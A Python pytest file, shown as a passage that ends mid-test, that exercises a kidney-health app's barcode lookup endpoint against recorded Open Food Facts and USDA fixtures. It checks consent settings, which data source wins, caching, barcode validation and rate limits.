"""``POST /api/foods/barcode`` end to end (note 03 R1, R3, R4, R6, R11; §6 items 10–11; §9 B3, B4, B7, B8, B11).

Open Food Facts and FoodData Central answer from the recorded fixtures (tests/fixtures/off, /usda) through
``httpx2.MockTransport``. Nothing here touches the network: the transport spies fail on any request they
do not know.
"""
from __future__ import annotations

import csv
import io
import json
import sqlite3
import zipfile
from typing import Any, Iterator

import httpx2
import pytest

import app.foods as foods_module
from app import barcode, egress, off
from app.auth import ratelimit
from app.main import APP_VERSION
from barcode_support import Replay, load, response_for
from conftest import DAY, HTTPS_URL, FakeClock, add_user, make_settings, signed_in_client

USDA_KEY = "SHARED-ENV-KEY-0123456789abcdef"
OFF_FIXTURES = ("diet_coke_v3.4", "kraft_mac_cheese_v3.4", "lays_classic_v3.4", "nutella_v3.4", "not_found_v3.4",
                "lays_1oz_v3.4", "lays_1125oz_v3.4")
USDA_FIXTURES = ("search_028400421584", "search_028400161909", "search_0028400161909", "search_00028400161909",
                 "search_049000028911", "search_0049000028911", "search_00049000028911",
                 "food_1633665", "food_1458203", "food_2742723")


class World:
    """The app under test and its two upstream spies."""

    def __init__(self, client, off: Replay, usda: Replay) -> None:
        self.client = client
        self.off = off
        self.usda = usda

    def scan(self, code: str, fmt: str = "unknown", client=None, **extra: Any) -> httpx2.Response:
        return (client or self.client).post("/api/foods/barcode", json={"code": code, "format": fmt, **extra})

    def calls(self) -> int:
        return len(self.off.requests) + len(self.usda.requests)


def _patch_upstreams(monkeypatch: pytest.MonkeyPatch) -> tuple[Replay, Replay]:
    off_replay = Replay(*(load("off", n) for n in OFF_FIXTURES))
    # Any other barcode form: FoodData Central's real answer for a barcode it does not have (recorded).
    empty_search = load("usda", "search_049000028911")
    usda_replay = Replay(*(load("usda", n) for n in USDA_FIXTURES),
                         handlers={f"{foods_module.USDA_BASE_URL}/foods/search": lambda request: response_for(empty_search)})
    monkeypatch.setattr(barcode, "off_transport", lambda: off_replay)
    monkeypatch.setattr(barcode, "sleep", lambda seconds: None)
    monkeypatch.setattr(foods_module, "usda_client",
                        lambda: httpx2.Client(base_url=foods_module.USDA_BASE_URL, transport=usda_replay))
    return off_replay, usda_replay


def enable_off(client, consent: bool = True) -> None:
    assert client.patch("/api/admin/settings", json={"food.off_enabled": True}).status_code == 200
    if consent:
        assert client.patch("/api/me/settings", json={"food.off_consent": True}).status_code == 200


@pytest.fixture
def world(tmp_path, foods_json, monkeypatch) -> Iterator[World]:
    """OFF on and agreed to; no USDA key."""
    off_replay, usda_replay = _patch_upstreams(monkeypatch)
    with signed_in_client(make_settings(tmp_path, foods_json), base_url=HTTPS_URL) as c:
        enable_off(c)
        yield World(c, off_replay, usda_replay)


@pytest.fixture
def world_only_usda(tmp_path, foods_json, monkeypatch) -> Iterator[World]:
    """Open Food Facts off (the default), a shared USDA key."""
    off_replay, usda_replay = _patch_upstreams(monkeypatch)
    with signed_in_client(make_settings(tmp_path, foods_json, usda_api_key=USDA_KEY), base_url=HTTPS_URL) as c:
        yield World(c, off_replay, usda_replay)


@pytest.fixture
def world_usda(tmp_path, foods_json, monkeypatch) -> Iterator[World]:
    """OFF on and agreed to, and a shared USDA key."""
    off_replay, usda_replay = _patch_upstreams(monkeypatch)
    with signed_in_client(make_settings(tmp_path, foods_json, usda_api_key=USDA_KEY), base_url=HTTPS_URL) as c:
        enable_off(c)
        yield World(c, off_replay, usda_replay)


# --------------------------------------------------------------------------- #
# Off by default: nothing is sent (ARCHITECTURE v0.3 item 8)
# --------------------------------------------------------------------------- #


def test_off_by_default_nothing_leaves_the_server(tmp_path, foods_json, monkeypatch) -> None:
    """The transport spy sits under everything: the SSRF-checked transport, DNS and the replay hooks."""
    sent: list[str] = []

    def spy(self, request):  # noqa: ANN001
        sent.append(str(request.url))
        raise AssertionError("an outbound request was made")

    monkeypatch.setattr(egress.CheckedTransport, "handle_request", spy)
    monkeypatch.setattr(egress, "system_resolver", lambda host, port: sent.append(f"dns:{host}") or [])
    monkeypatch.setattr(httpx2.HTTPTransport, "handle_request", spy)
    with signed_in_client(make_settings(tmp_path, foods_json), base_url=HTTPS_URL) as c:
        assert c.get("/api/admin/settings").json()["settings"]["food.off_enabled"]["value"] is False
        for code in ("049000028911", "3017624010701", "96385074"):
            r = c.post("/api/foods/barcode", json={"code": code})
            assert r.status_code == 503 and r.json()["reason"] == "lookups_off", r.text
            assert r.json()["gtin"].isdigit() and "Enter the food from its label" in r.json()["detail"]
    assert sent == []


def test_consent_is_needed_even_when_the_admin_turned_it_on(tmp_path, foods_json, monkeypatch) -> None:
    off_replay, usda_replay = _patch_upstreams(monkeypatch)
    with signed_in_client(make_settings(tmp_path, foods_json), base_url=HTTPS_URL) as c:
        enable_off(c, consent=False)
        r = c.post("/api/foods/barcode", json={"code": "049000028911"})
        assert r.status_code == 503 and r.json()["reason"] == "not_configured"
        assert "Settings" in r.json()["detail"]
    assert off_replay.requests == [] and usda_replay.requests == []


# --------------------------------------------------------------------------- #
# Found
# --------------------------------------------------------------------------- #


def test_diet_coke_from_open_food_facts(world: World) -> None:
    r = world.scan("049000028911", "upc_a")
    assert r.status_code == 200, r.text
    body = r.json()
    food = body["food"]
    assert body["gtin"] == "00049000028911" and body["source"] == "off"
    assert body["attribution"] == {"text": "Product data © Open Food Facts contributors, ODbL",
                                   "url": "https://world.openfoodfacts.org/product/0049000028911", "license": "ODbL-1.0"}
    assert body["attributions"] == [body["attribution"]]
    assert food["source"] == "off" and food["name"] == "Diet Coke Soft Drink" and food["brand"] == "Coke"
    assert food["gtin"] == "00049000028911" and food["source_license"] == "ODbL-1.0"
    assert food["source_url"] == "https://world.openfoodfacts.org/product/0049000028911"
    assert food["serving_g"] == 354.9 and food["serving_desc"] == "1 can (354.9 mL)"
    assert food["nutrients"]["potassium_mg"] is None and food["nutrients"]["sodium_mg"] == 40
    assert food["nutrients"]["fluid_ml"] == 355
    assert set(food["flags"]) == {"phosphate_additive", "counts_as_fluid", "processed"}
    assert food["additives"] == ["e338"]
    kidney = ["potassium_unknown", "phosphorus_unknown"] if off.EDITION == "kidney" else []  # Feed Me does not show these
    assert [q["code"] for q in body["quality"]] == ["crowd_sourced", "ml_as_g", *kidney]
    assert body["quality"] == food["quality"]
    assert {(w["nutrient"], w["level"], w["flag"]) for w in food["warnings"]} >= {("phosphorus_mg", "high", "phosphate_additive")}
    request = world.off.requests[0]
    assert request.url.path == "/api/v3.4/product/0049000028911"
    assert request.headers["User-Agent"] == f"KidneyHealth/{APP_VERSION} (https://github.com/ksullivan86/kidney-health)"
    assert world.usda.requests == []  # no USDA key on this server


def test_the_scanned_food_appears_in_search_and_can_be_logged(world: World) -> None:
    food = world.scan("049000028911").json()["food"]
    hits = world.client.get("/api/foods", params={"q": "diet coke"}).json()["foods"]
    assert [h["id"] for h in hits] == [food["id"]]
    entry = world.client.post("/api/log", json={"date": DAY, "meal": "lunch", "food_id": food["id"]})
    assert entry.status_code == 201, entry.text
    assert world.client.put(f"/api/foods/{food['id']}", json={"name": "x", "serving_desc": "1", "serving_g": 1}).status_code == 409


def test_second_scan_is_answered_locally(world: World) -> None:
    first = world.scan("049000028911").json()
    calls = world.calls()
    second = world.scan("0049000028911", "ean_13")
    assert second.status_code == 200 and second.json()["food"]["id"] == first["food"]["id"]
    assert world.calls() == calls


def test_all_three_decoder_shapes_find_the_same_row(world: World) -> None:
    ids = {world.scan(code, fmt).json()["food"]["id"] for code, fmt in
           (("049000028911", "upc_a"), ("0049000028911", "ean_13"), ("00049000028911", "unknown"))}
    assert len(ids) == 1


def test_prepared_values_and_eu_salt_labels(world: World) -> None:
    kraft = world.scan("0021000658831").json()
    assert kraft["food"]["serving_desc"] == "1 serving (70.874 g) as sold, prepared"
    assert "prepared_values" in [q["code"] for q in kraft["quality"]]
    assert "phosphate_additive" in kraft["food"]["flags"]
    nutella = world.scan("3017624010701").json()
    codes = [q["code"] for q in nutella["quality"]]
    assert "sodium_from_salt" in codes and "carbs_available" in codes and "no_serving" in codes
    assert nutella["food"]["serving_desc"] == "100 g"


def test_a_prepared_only_product_is_logged_in_servings_never_grams(world: World) -> None:
    """Review C7: 198 g of prepared macaroni counted as 2.8 servings of a 70.9 g dry weight (140 g carbs)."""
    kraft = world.scan("0021000658831").json()["food"]
    day = "2026-10-05"
    r = world.client.post("/api/log", json={"date": day, "meal": "dinner", "food_id": kraft["id"], "grams": 198})
    assert r.status_code == 400 and r.json()["detail"].startswith("grams: ") and "log it in servings" in r.json()["detail"]
    r = world.client.post("/api/log", json={"date": day, "meal": "dinner", "food_id": kraft["id"], "servings": 1})
    assert r.status_code == 201
    entry = r.json()
    assert (entry["nutrients"]["carbs_g"], entry["nutrients"]["calories_kcal"], entry["grams"]) == (50, 350, None)
    assert world.client.put(f"/api/log/{entry['id']}", json={"grams": 198}).status_code == 400
    assert world.client.put(f"/api/log/{entry['id']}", json={"servings": 1.5}).json()["nutrients"]["carbs_g"] == 75
    batch = world.client.post("/api/log/batch", json={"entries": [
        {"date": day, "meal": "lunch", "food_id": kraft["id"], "grams": 100, "client_id": "c7-batch-1"}]})
    assert batch.status_code == 400
    # Guidance "what if" swaps by weight are refused the same way.
    r = world.client.get("/api/guidance/swaps", params={"food_id": kraft["id"], "grams": 198, "meal": "dinner", "date": day})
    assert r.status_code == 400 and "log it in servings" in r.json()["detail"]


def _synthetic_off(world: World, code12: str, product: dict[str, Any]) -> str:
    """Answer ``code12`` (a UPC-A without its check digit) with ``product``; returns the full UPC-A."""
    from app import gtin as gtin_module

    digits = code12 + str(gtin_module.check_digit(code12))
    doc = json.loads(json.dumps(load("off", "kraft_mac_cheese_v3.4")))
    doc["request"]["url"] = doc["request"]["url"].replace("0021000658831", "0" + digits)
    doc["body"] = {"code": "0" + digits, "status": "success", "result": {"id": "product_found"},
                   "product": {"code": "0" + digits, **product}}
    world.off.add(doc)
    return digits


def test_a_per_serving_label_without_a_serving_weight_is_entered_from_the_label(world: World) -> None:
    """Review L6: "1 bar" values must not be stored as per 100 g; the 404 names the product and says why."""
    code = _synthetic_off(world, "01234567890", {
        "product_name": "Protein bar", "serving_size": "1 bar", "nutrition_data_per": "serving",
        "nutriments": {"energy-kcal_serving": 200, "proteins_serving": 20, "potassium_serving": 350}})
    r = world.scan(code)
    assert r.status_code == 404, r.text
    body = r.json()
    assert body["name"] == "Protein bar" and "per serving but not how much a serving weighs" in body["detail"]


def test_an_entry_by_weight_whose_food_lost_its_weight_keeps_its_servings(world: World) -> None:
    """A by-weight entry of a food that was later re-mapped as prepared-only: copy-day and edits keep the
    servings instead of failing or re-deriving from a weight that no longer describes the values."""
    import sqlite3 as _sqlite3

    kraft = world.scan("0021000658831").json()["food"]
    entry = world.client.post("/api/log", json={"date": "2026-10-05", "meal": "dinner", "food_id": kraft["id"],
                                                "servings": 1}).json()
    conn = _sqlite3.connect(world.client.app.state.settings.db_path)
    conn.execute("UPDATE log_entries SET grams = 70.9 WHERE id = ?", (entry["id"],))  # as if logged by weight earlier
    conn.commit()
    conn.close()
    r = world.client.post("/api/log/copy-day", json={"from_date": "2026-10-05", "to_date": "2026-10-06"})
    assert r.status_code in (200, 201), r.text
    copied = world.client.get("/api/log", params={"date": "2026-10-06"}).json()["entries"]
    assert [(e["servings"], e["grams"]) for e in copied] == [(1, None)]
    edited = world.client.put(f"/api/log/{entry['id']}", json={"note": "with peas"}).json()
    assert (edited["servings"], edited["grams"]) == (1, None)


# --------------------------------------------------------------------------- #
# Not found, no nutrition, negative cache (R3, §9 B11)
# --------------------------------------------------------------------------- #


def test_not_found_and_the_negative_cache(world: World, fake_clock: FakeClock) -> None:
    r = world.scan("0099999999990")
    assert r.status_code == 404
    body = r.json()
    assert body["detail"].startswith("No product with this barcode") and body["gtin"] == "00099999999990" and body["name"] is None
    assert body["contribute_url"] == "https://world.openfoodfacts.org/cgi/product.pl?type=search_or_add&action=display&code=0099999999990"
    assert body["checked"] == {"off": "not_found", "usda": "unavailable"} or body["checked"]["off"] == "not_found"
    assert len(world.off.requests) == 1
    fake_clock.advance(hours=23)
    assert world.scan("0099999999990").status_code == 404
    assert len(world.off.requests) == 1  # remembered for 24 h
    fake_clock.advance(hours=2)
    assert world.scan("0099999999990").status_code == 404
    assert len(world.off.requests) == 2


def test_not_found_names_only_the_databases_asked(world: World) -> None:
    body = world.scan("0099999999990").json()
    assert body["detail"].startswith("No product with this barcode in Open Food Facts. Enter it from the label")


def test_not_found_by_usda_alone_does_not_name_open_food_facts(world_only_usda: World) -> None:
    body = world_only_usda.scan("0099999999990").json()
    assert body["checked"] == {"off": "disabled", "usda": "not_found"}
    assert body["detail"].startswith("USDA does not list this barcode.")
    assert barcode.not_found_message({"off": "not_found", "usda": "not_found"}).startswith(
        "No product with this barcode in USDA FoodData Central or Open Food Facts.")


def test_open_food_facts_is_never_used_unless_the_person_picked_it(tmp_path, foods_json, monkeypatch) -> None:
    """Owner, 2026-12-26: "it still using open food facts even when i only have usda selected". Not picked: never asked, not even as
    the backup, and the answer says what USDA said."""
    off_replay, usda_replay = _patch_upstreams(monkeypatch)
    with signed_in_client(make_settings(tmp_path, foods_json, usda_api_key=USDA_KEY), base_url=HTTPS_URL) as c:
        enable_off(c, consent=False)
        w = World(c, off_replay, usda_replay)
        r = w.scan("3017624010701")  # Nutella: Open Food Facts knows it, USDA does not
        assert r.status_code == 404 and r.json()["detail"] == barcode.USDA_NOT_FOUND
        assert r.json()["checked"] == {"off": "consent_required", "usda": "not_found"}
        assert off_replay.requests == [] and usda_replay.requests
        assert c.patch("/api/me/settings", json={"food.off_consent": True}).status_code == 200
        r = w.scan("3017624010701")
        assert r.status_code == 200 and r.json()["source"] == "off"
        food = r.json()["food"]
        item = c.post("/api/pantry", json={"name": "Nutella", "food_id": food["id"], "place": "cupboard", "packs": 1}).json()
        # Turned off again: the saved food is no answer either, nor in a search. The pantry keeps it.
        assert c.patch("/api/me/settings", json={"food.off_consent": False}).status_code == 200
        calls = len(off_replay.requests)
        for refresh in (False, True):
            r = w.scan("3017624010701", refresh=refresh)
            assert r.status_code == 404 and r.json()["detail"] == barcode.USDA_NOT_FOUND
        assert c.get("/api/foods", params={"q": "nutella"}).json()["foods"] == []
        assert next(i for i in c.get("/api/pantry").json()["items"] if i["id"] == item["id"])["food_id"] == food["id"]
        assert len(off_replay.requests) == calls
        # An untouched copy of it is Open Food Facts' data too; a corrected one is the person's own.
        copy = c.post(f"/api/foods/{food['id']}/copy").json()
        assert w.scan("3017624010701").status_code == 404
        body = {k: copy[k] for k in ("name", "brand", "category", "serving_desc", "serving_g", "flags", "kidney_notes", "gtin",
                                     "ingredients_text")} | {"nutrients": {**copy["nutrients"], "calories_kcal": 540}}
        conn = sqlite3.connect(c.app.state.settings.db_path)
        conn.execute("UPDATE foods SET created_at = '2026-01-01T00:00:00Z' WHERE id = ?", (copy["id"],))
        conn.commit()
        conn.close()
        assert c.put(f"/api/foods/{copy['id']}", json=body).status_code == 200
        r = w.scan("3017624010701")
        assert r.status_code == 200 and r.json()["source"] == "local" and r.json()["food"]["nutrients"]["calories_kcal"] == 540


def test_without_open_food_facts_a_slow_usda_says_so(tmp_path, foods_json, monkeypatch) -> None:
    off_replay, usda_replay = _patch_upstreams(monkeypatch)
    with signed_in_client(make_settings(tmp_path, foods_json, usda_api_key=USDA_KEY), base_url=HTTPS_URL) as c:
        enable_off(c)
        w = World(c, off_replay, usda_replay)
        real = foods_module.usda_find_by_gtin

        def slow(gtin14: str, *args: Any, **kwargs: Any) -> None:
            raise foods_module.UsdaError(502, "timeout")

        monkeypatch.setattr(foods_module, "usda_find_by_gtin", slow)
        assert w.scan("0028400161909").json()["source"] == "off"
        assert c.patch("/api/me/settings", json={"food.off_consent": False}).status_code == 200
        r = w.scan("0028400161909")
        assert r.status_code == 502 and r.json()["detail"] == barcode.USDA_UNREACHABLE
        monkeypatch.setattr(foods_module, "usda_find_by_gtin", real)
        c.app.state.barcode.usda_paused_until = 0.0
        assert w.scan("0028400161909").json()["source"] == "usda"


def _old_mixed_food(conn: sqlite3.Connection) -> int:
    """What versions before 0.34 saved: USDA's food with the gaps filled from Open Food Facts, linked to the first person."""
    foods_module.insert_food(
        conn, source="usda", fdc_id=1458203, name="CHIPS", brand="OLD", serving_desc="1 oz", serving_g=28.0,
        nutrients={"calories_kcal": 160.0, "protein_g": 2.0, "carbs_g": 15.0, "fat_g": 10.0, "potassium_mg": 999.0},
        flags=["processed"], provenance=foods_module.Provenance(
            gtin="00028400161909", source_url=foods_module.USDA_HOME_URL, source_license="CC0-1.0 AND ODbL-1.0",
            quality=("crowd_sourced", "filled_from_off:potassium_mg", "phosphorus_unknown")))
    food_id = conn.execute("SELECT id FROM foods WHERE brand = 'OLD'").fetchone()[0]
    foods_module.link_food(conn, conn.execute("SELECT MIN(id) FROM users").fetchone()[0], food_id)
    conn.commit()
    return food_id


def _rows(client) -> sqlite3.Connection:
    conn = sqlite3.connect(client.app.state.settings.db_path)
    conn.row_factory = sqlite3.Row
    return conn


@pytest.mark.parametrize("consent", [True, False])
def test_an_old_food_with_both_sources_in_it_becomes_usdas_at_the_next_scan(world_usda: World, consent: bool) -> None:
    """Owner, 2026-12-26: a bag of chips credited USDA and Open Food Facts together, with Open Food Facts off."""
    c = world_usda.client
    conn = _rows(c)
    old = _old_mixed_food(conn)
    assert c.patch("/api/me/settings", json={"food.off_consent": consent}).status_code == 200
    body = world_usda.scan("0028400161909").json()
    assert body["source"] == "usda" and body["food"]["id"] == old and body["warning"] is None
    assert [a["license"] for a in body["attributions"]] == ["CC0-1.0"] and body["food"]["source_license"] == "CC0-1.0"
    assert body["food"]["nutrients"]["potassium_mg"] != 999.0
    assert not [q for q in body["quality"] if q["code"] in ("crowd_sourced", "filled_from_off")]
    assert world_usda.off.requests == []


def test_old_mixed_foods_are_put_right_at_the_start(world_usda: World) -> None:
    c = world_usda.client
    conn = _rows(c)
    old = _old_mixed_food(conn)
    mine = c.post(f"/api/foods/{old}/copy").json()["id"]
    conn.execute("UPDATE foods SET potassium_mg = 111, updated_at = '2099-01-01T00:00:00Z' WHERE id = ?", (mine,))  # corrected by hand
    conn.commit()
    # Nothing kept from USDA: the numbers that came from Open Food Facts become unknown.
    assert barcode.separate_sources(conn) == 1
    row = conn.execute("SELECT * FROM foods WHERE id = ?", (old,)).fetchone()
    assert row["potassium_mg"] is None and row["calories_kcal"] == 160 and row["source_license"] == "CC0-1.0"
    assert json.loads(row["quality_json"]) == ["phosphorus_unknown", "potassium_unknown"]
    assert conn.execute("SELECT potassium_mg FROM foods WHERE id = ?", (mine,)).fetchone()[0] == 111
    assert barcode.separate_sources(conn) == 0
    # With USDA's answer kept from an earlier lookup: its food, whole.
    conn.execute("UPDATE foods SET hidden = 1 WHERE id = ?", (mine,))
    conn.commit()
    world_usda.scan("0028400161909", refresh=True)
    conn.execute("UPDATE foods SET source_license = 'CC0-1.0 AND ODbL-1.0', calories_kcal = 1 WHERE id = ?", (old,))
    conn.commit()
    assert barcode.separate_sources(conn) == 1
    row = conn.execute("SELECT * FROM foods WHERE id = ?", (old,)).fetchone()
    assert row["calories_kcal"] != 1 and row["source_license"] == "CC0-1.0" and row["brand"] != "OLD"


def test_negative_cache_is_purged_daily(world: World, fake_clock: FakeClock) -> None:
    world.scan("0099999999990")
    from app.db import connect

    db_path = world.client.app.state.settings.db_path
    conn = connect(db_path)
    assert conn.execute("SELECT COUNT(*) FROM barcode_cache WHERE status = 'not_found'").fetchone()[0] == 1
    conn.close()
    fake_clock.advance(hours=49)
    world.scan("049000028911")  # any lookup runs the daily purge first
    conn = connect(db_path)
    assert conn.execute("SELECT COUNT(*) FROM barcode_cache WHERE status = 'not_found'").fetchone()[0] == 0
    assert conn.execute("SELECT COUNT(*) FROM barcode_cache WHERE status = 'found'").fetchone()[0] == 1
    conn.close()


def test_found_without_nutrition_facts_offers_the_name(world: World) -> None:
    r = world.scan("028400421584", "upc_a")
    assert r.status_code == 404
    assert r.json()["name"] == "Product 0028400421584" and "no nutrition facts" in r.json()["detail"]


# --------------------------------------------------------------------------- #
# USDA FoodData Central branded (R4)
# --------------------------------------------------------------------------- #


def test_usda_fills_in_when_open_food_facts_has_no_nutrition(world_usda: World) -> None:
    r = world_usda.scan("028400421584", "upc_a")
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["source"] == "usda" and body["food"]["fdc_id"] == 1633665
    assert body["attribution"]["license"] == "CC0-1.0" and body["attributions"] == [body["attribution"]]
    assert body["food"]["nutrients"]["potassium_mg"] == 350 and body["food"]["gtin"] == "00028400421584"
    assert body["food"]["source_license"] == "CC0-1.0"
    assert [r.url.params.get("query") for r in world_usda.usda.requests if r.url.path.endswith("/search")] == ["028400421584"]
    assert all(req.headers["X-Api-Key"] == USDA_KEY for req in world_usda.usda.requests)


def test_usda_answers_first_and_open_food_facts_gets_no_request(world_usda: World) -> None:
    """Diet Coke and Lay's are in both databases. USDA's label values are used and nothing is mixed in."""
    body = world_usda.scan("049000028911", "upc_a").json()
    food = body["food"]
    assert body["source"] == "usda" and food["fdc_id"] == 2742723 and body["warning"] is None
    assert food["nutrients"]["potassium_mg"] == 0 and food["nutrients"]["sodium_mg"] == 40  # USDA works out 39; the can says 40
    assert {"phosphate_additive", "counts_as_fluid"} <= set(food["flags"])  # from USDA's own ingredient list
    assert food["source_license"] == "CC0-1.0" and [a["license"] for a in body["attributions"]] == ["CC0-1.0"]
    searches = [r.url.params.get("query") for r in world_usda.usda.requests if r.url.path.endswith("/search")]
    assert searches == ["049000028911", "0049000028911", "00049000028911"]
    assert world_usda.scan("0028400161909").json()["source"] == "usda"
    assert world_usda.off.requests == []


def test_open_food_facts_is_the_backup_and_says_so(world_usda: World) -> None:
    body = world_usda.scan("3017624010701").json()  # Nutella: USDA does not list it
    assert body["source"] == "off" and body["warning"] == f"{off.WARNING} USDA does not list this product."
    # The food can be logged at once: the warning stops nothing.
    r = world_usda.client.post("/api/log", json={"date": DAY, "meal": "snack", "food_id": body["food"]["id"], "servings": 1})
    assert r.status_code == 201, r.text


def test_the_warning_says_when_usda_was_not_asked(world: World) -> None:
    body = world.scan("049000028911").json()  # no key
    assert body["source"] == "off" and body["warning"].endswith("USDA lookups are not set up here.")
    again = world.scan("049000028911").json()  # the saved food says so too
    assert again["warning"] == body["warning"] and len(world.off.requests) == 1


def test_open_food_facts_answers_while_usda_fails_and_usda_gets_a_pause(world_usda: World, monkeypatch, fake_clock: FakeClock) -> None:
    asked: list[str] = []

    def down(gtin14: str, *args: Any, **kwargs: Any) -> None:
        asked.append(gtin14)
        raise foods_module.UsdaError(502, "timeout")

    monkeypatch.setattr(foods_module, "usda_find_by_gtin", down)
    body = world_usda.scan("0028400161909").json()
    assert body["source"] == "off" and body["warning"].endswith("USDA could not be asked just now.")
    assert world_usda.scan("3017624010701").json()["source"] == "off"
    assert len(asked) == 2  # tried twice for the first scan, then not again right away: a scan must not wait for it each time
    fake_clock.advance(seconds=barcode.USDA_PAUSE_S + 1)
    world_usda.scan("0028400161909")
    assert len(asked) == 4


def test_one_slow_answer_from_usda_does_not_lead_to_open_food_facts(world_usda: World, monkeypatch) -> None:
    """Owner, 2026-12-26: a scan used Open Food Facts though USDA has the product."""
    real, asked = foods_module.usda_find_by_gtin, []

    def slow_once(gtin14: str, *args: Any, **kwargs: Any) -> Any:
        asked.append(gtin14)
        if len(asked) == 1:
            raise foods_module.UsdaError(502, "timeout")
        return real(gtin14, *args, **kwargs)

    monkeypatch.setattr(foods_module, "usda_find_by_gtin", slow_once)
    body = world_usda.scan("0028400161909").json()
    assert body["source"] == "usda" and len(asked) == 2 and world_usda.off.requests == []


@pytest.mark.parametrize("status", [429, 503])
def test_a_refused_usda_key_is_not_tried_twice(world_usda: World, monkeypatch, status: int) -> None:
    asked: list[str] = []

    def refuse(gtin14: str, *args: Any, **kwargs: Any) -> None:
        asked.append(gtin14)
        raise foods_module.UsdaError(status, "no")

    monkeypatch.setattr(foods_module, "usda_find_by_gtin", refuse)
    assert world_usda.scan("0028400161909").json()["source"] == "off" and len(asked) == 1


def test_a_usda_record_without_nutrition_leaves_it_to_open_food_facts(world_usda: World, monkeypatch) -> None:
    record = {"description": "CHIPS", "dataType": "Branded", "gtinUpc": "0028400161909", "servingSize": 28, "servingSizeUnit": "g"}
    monkeypatch.setattr(foods_module, "usda_find_by_gtin", lambda gtin14, *a, **k: (77, record))
    body = world_usda.scan("0028400161909").json()
    assert body["source"] == "off" and body["warning"].endswith("USDA lists this product without nutrition facts.")
    assert world_usda.client.patch("/api/me/settings", json={"food.off_consent": False}).status_code == 200
    r = world_usda.scan("0028400161909")
    assert r.status_code == 404 and r.json()["detail"] == barcode.NO_NUTRITION_USDA and r.json()["name"]


def test_a_saved_open_food_facts_food_gives_way_to_usda(world: World, monkeypatch) -> None:
    """The next scan asks USDA once. Its food replaces the saved one for everyone who had it; what was logged stays."""
    sam = add_user(world.client)
    assert sam.patch("/api/me/settings", json={"food.off_consent": True}).status_code == 200
    old = world.scan("0028400161909").json()["food"]
    assert world.scan("0028400161909", client=sam).json()["food"]["id"] == old["id"]
    entry = world.client.post("/api/log", json={"date": DAY, "meal": "snack", "food_id": old["id"], "servings": 1}).json()
    item = world.client.post("/api/pantry", json={"name": "Chips", "food_id": old["id"], "place": "cupboard", "packs": 1}).json()
    calls = len(world.off.requests)
    assert world.client.put("/api/admin/keys/usda", json={"api_key": USDA_KEY}).status_code in (200, 204)

    body = world.scan("0028400161909").json()
    new = body["food"]
    assert body["source"] == "usda" and body["warning"] is None and new["fdc_id"] == 1458203
    assert len(world.off.requests) == calls
    for c in (world.client, sam):
        found = [f["id"] for f in c.get("/api/foods", params={"q": new["name"]}).json()["foods"]]
        assert new["id"] in found and old["id"] not in found
    day = world.client.get("/api/log", params={"date": DAY}).json()
    assert entry["nutrients"] in [e["nutrients"] for e in day["entries"]]
    kept = next(i for i in world.client.get("/api/pantry").json()["items"] if i["id"] == item["id"])
    assert kept["food_id"] == new["id"]
    asked = world.calls()
    assert world.scan("0028400161909").json()["food"]["id"] == new["id"] and world.calls() == asked  # once


def test_a_saved_food_is_answered_when_the_lookup_limit_is_reached(world: World, monkeypatch) -> None:
    food = world.scan("049000028911").json()["food"]
    for _ in range(barcode.LOOKUPS_PER_HOUR + 2):
        r = world.scan("049000028911")
        assert r.status_code == 200 and r.json()["food"]["id"] == food["id"]
    assert r.json()["warning"].endswith("USDA could not be asked just now.")


def test_usda_only_when_open_food_facts_is_off(tmp_path, foods_json, monkeypatch) -> None:
    off_replay, usda_replay = _patch_upstreams(monkeypatch)
    with signed_in_client(make_settings(tmp_path, foods_json, usda_api_key=USDA_KEY), base_url=HTTPS_URL) as c:
        r = c.post("/api/foods/barcode", json={"code": "0028400161909"})
        assert r.status_code == 200 and r.json()["source"] == "usda" and r.json()["food"]["fdc_id"] == 1458203
        r = c.post("/api/foods/barcode", json={"code": "0099999999990"})
        assert r.status_code == 404 and r.json()["checked"] == {"off": "disabled", "usda": "not_found"}
        assert c.patch("/api/admin/settings", json={"food.usda_branded_barcode": False}).status_code == 200
        r = c.post("/api/foods/barcode", json={"code": "3017624010701"})
        assert r.status_code == 503 and r.json()["reason"] == "lookups_off"
    assert off_replay.requests == []


# --------------------------------------------------------------------------- #
# Refusals before any lookup (R2, F6)
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize("code, fmt, reason", [
    ("049000028912", "upc_a", "check_digit"),
    ("04900002891", "unknown", "format"),
    ("abcdefghijkl", "unknown", "format"),
    ("2123450000005", "ean_13", "restricted"),   # in-store weighed item
    ("0412345000001", "ean_13", "restricted"),
    ("9780306406157", "ean_13", "isbn"),
    ("9771234567003", "ean_13", "issn"),
    ("0512345000008", "ean_13", "coupon"),
    ("9912345678909", "ean_13", "coupon"),
    ("97700005", "ean_8", "reserved"),
])
def test_refused_codes_never_reach_a_provider(world: World, code: str, fmt: str, reason: str) -> None:
    r = world.scan(code, fmt)
    assert r.status_code == 400, r.text
    assert r.json()["reason"] == reason
    assert world.calls() == 0


@pytest.mark.parametrize("body", [{"code": ""}, {"code": "1" * 65}, {"code": "049000028911", "format": "qr_code"},
                                  {"code": "049000028911", "extra": 1}, {"code": 49000028911}, {}])
def test_malformed_bodies(world: World, body: dict) -> None:
    r = world.client.post("/api/foods/barcode", json=body)
    assert r.status_code == 400 and "detail" in r.json()
    assert world.calls() == 0


# --------------------------------------------------------------------------- #
# Pacing and upstream failures (R3)
# --------------------------------------------------------------------------- #


def test_per_person_hourly_limit(world: World, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setitem(ratelimit.LIMITS, "barcode", ratelimit.Limit("barcode", 3, 3600, "Too many barcode lookups this hour."))
    for _ in range(3):
        assert world.scan("0099999999990").status_code == 404
    r = world.scan("0099999999990")
    assert r.status_code == 429 and int(r.headers["Retry-After"]) > 0
    # Refusals of bad codes do not count and are still answered.
    assert world.scan("049000028912").status_code == 400


def test_server_wide_bucket(world: World) -> None:
    assert world.client.patch("/api/admin/settings", json={"food.off_rate_per_minute": 1}).status_code == 200
    assert world.scan("049000028911").status_code == 200
    r = world.scan("3017624010701")
    assert r.status_code == 429 and r.headers["Retry-After"] == "60" and r.json()["retry_after"] == 60
    assert len(world.off.requests) == 1  # no silent queue, no upstream call
    assert world.scan("049000028911").status_code == 200  # a product the person has needs no token


def test_upstream_503_is_retried_once_then_502(tmp_path, foods_json, monkeypatch) -> None:
    _patch_upstreams(monkeypatch)
    calls: list[str] = []

    def busy(request: httpx2.Request) -> httpx2.Response:
        calls.append(str(request.url))
        return httpx2.Response(503, text="<html>busy</html>")

    monkeypatch.setattr(barcode, "off_transport", lambda: httpx2.MockTransport(busy))
